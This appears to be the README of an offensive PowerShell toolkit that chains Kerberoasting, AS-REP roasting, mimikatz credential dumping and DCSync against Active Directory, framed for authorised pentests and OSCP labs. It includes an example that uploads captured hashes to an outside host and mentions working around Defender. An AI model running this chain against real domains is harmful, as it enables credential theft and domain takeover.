# markad

One-stop AD attack wizard, driven by a numbered menu (in the spirit of
[LFIRecon](../LFI/LFIRecon)'s wizard: pick a step, see a ✓ mark and a
suggested next move, loop back). Runs [markroast](../markroast)
(Kerberoasting + AS-REP roasting), [markkatz](../markkatz) (LSASS/SAM/DPAPI
via mimikatz), and optionally [markpeas-win](../markpeas-win) (local
privesc) — either individually or chained end-to-end via **[1] Full Auto**
— instead of you running each by hand and stitching the results together
yourself.

> Authorized security testing / OSCP / HTB lab use only.

---

## Quick start

```powershell
# Numbered menu -- pick a step, or [1] for the full chain
powershell -ep bypass -f markad.ps1

# Fully automated: the same chain as [1], no menu, no prompts
powershell -ep bypass -f markad.ps1 -Auto -Wordlist rockyou.txt

# Force the menu even somewhere auto-detected as non-interactive
powershell -ep bypass -f markad.ps1 -Wizard

# hashcat isn't on the target -- have it print the exact upload command instead
powershell -ep bypass -f markad.ps1 -UploadUrl http://10.10.14.3:8000/upload

# Point at engines that aren't next to the scripts
powershell -ep bypass -f markad.ps1 -RubeusPath C:\Tools\Rubeus.exe -MimikatzPath C:\Tools\mimikatz\x64\mimikatz.exe

# Print the literal manual commands (Rubeus/hashcat/mimikatz) and run nothing
powershell -ep bypass -f markad.ps1 -Man
```

**Note:** PowerShell flags use a single dash (`-Wizard`, `-Man`), not
double-dash (`--wizard`, `--man`) like Linux CLI tools — a double-dash flag
is silently ignored rather than erroring, which looks like it did nothing.

markad expects `markroast.ps1`, `markkatz.ps1`, and `markpeas-win.ps1` either
**next to this script** (drop all in the same folder on the target —
simplest for a real engagement) or at the sibling toolkit layout
`..\markroast\markroast.ps1` / `..\markkatz\markkatz.ps1` /
`..\markpeas-win\markpeas-win.ps1` (how this repo is laid out, for dev use).
Override with `-RoastScript` / `-KatzScript` / `-PeasScript`. markpeas-win is
optional — markad runs fully without it, just tells you it's missing when
`[5]`/Full Auto would have offered it.

## What you have to supply

Neither engine is bundled in the repo — drop them on the target yourself:

| Need | Where | Notes |
|------|-------|-------|
| **Rubeus.exe** | `C:\Tools\Rubeus.exe` (auto-found) or `-RubeusPath` | GhostPack; drives Kerberoast / AS-REP |
| **mimikatz.exe** | `C:\Tools\mimikatz\x64\mimikatz.exe` (auto-found) or `-MimikatzPath` | x64 build; drives creds + DCSync |
| **markpeas-win.ps1** | sibling folder or `-PeasScript` | optional; only for `[5]` local privesc |
| hashcat + wordlist | your **attacker** box, not the target | cracking never runs on the target |

## Single-file build (one copy to the target)

`markad-standalone.ps1` is the whole toolkit in one file — `markroast` and
`markkatz` are embedded and self-extract to a temp dir at runtime, so you copy
**one** file instead of getting the three-folder layout right on the target:

```powershell
powershell -ep bypass -f markad-standalone.ps1
powershell -ep bypass -f markad-standalone.ps1 -Auto -RubeusPath C:\Tools\Rubeus.exe -MimikatzPath C:\Tools\mimikatz\x64\mimikatz.exe
```

It behaves identically to the multi-file layout (the engines run byte-for-byte
the same). You still supply Rubeus.exe / mimikatz.exe as above; markpeas-win
stays external. Regenerate it after editing any of the three sources:

```powershell
powershell -ep bypass -f build-standalone.ps1
```

> Because the standalone embeds mimikatz command strings, on-host AMSI/Defender
> may flag it just as `markkatz.ps1` alone does — same local false positive,
> same `-ep bypass` / Defender-off handling as the separate scripts.

## The menu

```
  ==== markad :: main menu ====
    [1] Full Auto        - Kerberoast -> AS-REP -> creds (if admin) -> DCSync -> privesc, chained
    [2] Kerberoast only  - SPN accounts, any domain user
    [3] AS-REP roast     - DontRequirePreauth, no creds needed at all
    [4] Credential dump  - LSASS/SAM/DPAPI via mimikatz, needs local admin
    [5] Local privesc    - markpeas-win.ps1 enumeration
    [6] DCSync           - domain-wide hash dump, needs DA/replication rights (NOT local admin)
    [7] Man / cheatsheet - print the manual commands, run nothing
    [0] Summary + exit

  Suggested next: [2] Kerberoast first -- free info, no admin needed
```

Every step run gets a `[done]` mark next to it on the next redraw, and the
"Suggested next" line updates based on what's actually happened this
session — the same accumulate-state-then-suggest pattern as LFIRecon's
wizard, scaled down to markad's 5 real actions instead of 20+ sub-steps:

1. Not roasted yet → suggests `[2]` (free, no admin needed, do it first).
2. Roasted but not AS-REP'd → suggests `[3]` (cheap complementary check).
3. Not tried DCSync yet → suggests `[6]` (also costs nothing, no local admin
   needed — only works if your domain identity already has replication
   rights, but there's no downside to trying).
4. Cracked a password but not admin → suggests testing it for local admin,
   or `[5]` if nothing panned out.
5. Became admin but haven't dumped creds → suggests `[4]`.
6. Nothing left to try → points at `[0]` for the final summary.

**`[1]` Full Auto** runs all five steps in sequence — this is exactly what
`-Auto` does non-interactively, so testing one validates the other.

## What each step does

- **`[2]` Kerberoasting** (any domain user, no admin needed): `-Scope stats`
  first for free recon, then a sub-prompt for **all / admincount=1-only /
  single named account** (mirroring markroast's own `-Wizard`) before
  requesting + cracking tickets via markroast's RC4/AES-aware hashcat
  export. Non-interactive (`-Auto`) skips the sub-prompt and always sweeps
  all accounts.
- **`[3]` AS-REP roasting** (no valid credentials needed at all): a
  different attack surface (`DontRequirePreauth` accounts) — offered
  regardless of whether Kerberoasting found anything.
- **`[4]` Credential dumping** (needs local admin): runs markkatz if
  elevated. If not, instead of dead air it checks whether roasting already
  cracked a password and prints exactly how to test that account for local
  admin (`nxc smb ... -u <user> -p '<pass>'`) here or on other hosts.
- **`[5]` Local privesc**: runs markpeas-win.ps1 if available. Skips itself
  with a note if you're already elevated — no point enumerating for privesc
  you don't need.
- **`[6]` DCSync** (domain-wide hash dump): completely independent of local
  elevation — needs *your domain identity* (not this machine) to have
  replication rights. Prompts for a username (default `krbtgt`) or the
  whole domain, non-interactively defaults to `krbtgt` only (a full-domain
  dump is not something `-Auto` should do without asking). `krbtgt` and
  `*Admin*` accounts get flagged as high-value in the output.
- If hashcat isn't on this box (the normal case for a Windows target),
  markroast/markkatz print the exact transfer command themselves — pass
  `-UploadUrl` so that's a ready-to-paste `iwr -Method Put` line instead of
  a manual step you have to remember.

The **final summary** (`[0]`, or printed automatically after `-Auto`/Full
Auto) shows what got cracked (Kerberoast + AS-REP combined), what got
dumped, DCSync results, and — the part that used to require scrolling back
up through the whole transcript — the exact `hashcat`/`iwr` command for
every hash that's still uncracked, reprinted at the very end.

## `-Man` mode: manual commands, nothing executed

Pass `-Man` and markad prints the literal Rubeus/hashcat/mimikatz command
sequence the Full Auto chain would use — one block per step, copy-paste
ready — and exits without running or touching anything. Useful for:
- Typing each step yourself for OSCP-exam documentation or to learn the
  manual technique instead of relying on the wrapper.
- A machine where the wrapper can't run for some reason (execution policy,
  AV flagging the script content, etc.) but you still want the exact
  commands instead of re-deriving them from memory.

## Options

| Flag | Purpose |
|------|---------|
| `-Wizard` | Force the numbered menu even if auto-detected as non-interactive (e.g. piped input) |
| `-Auto` | Skip the menu; run the Full Auto chain once, no prompts |
| `-Man` | Print the manual command sequence only; run nothing |
| `-Help`, `-h` | Print usage/menu/options and exit; works standalone, no sub-tools needed |
| `-Wordlist <path>` | Passed through to markroast/markkatz for hash cracking, if hashcat is on this box |
| `-UploadUrl <url>` | Passed through to markroast/markkatz -- when hashcat isn't found locally (the common case), they print the exact `iwr -Method Put` command to send hashes to this URL instead of leaving you to work it out |
| `-RubeusPath` / `-MimikatzPath` | Passed through to markroast / markkatz |
| `-RoastScript` / `-KatzScript` / `-PeasScript` | Override where the three sub-tools live |
| `-OutDir <path>` | Where markad's own intermediate JSON files land (default: current directory) |
| `-NoColor` | Disable ANSI colour (passed through too) |

## Error handling

Every failure point — a sub-script missing, an engine binary not found, not
elevated, zero results — prints a plain-English reason and the exact next
command to run, rather than a bare error or silent nothing. If a sub-script
throws unexpectedly, markad catches it and tells you the direct command to
re-run standalone so you can see the full error.

## Why not just merge markroast and markkatz into one file?

They stay separate on purpose — they solve genuinely different problems
(Kerberoasting/AS-REP roasting need no privilege at all; LSASS/SAM/DPAPI
dumping needs local admin) and each is independently useful and testable on
its own. markad is the glue that chains them for the common case, but if you
already know which one you need, running it directly is still the fastest
path.
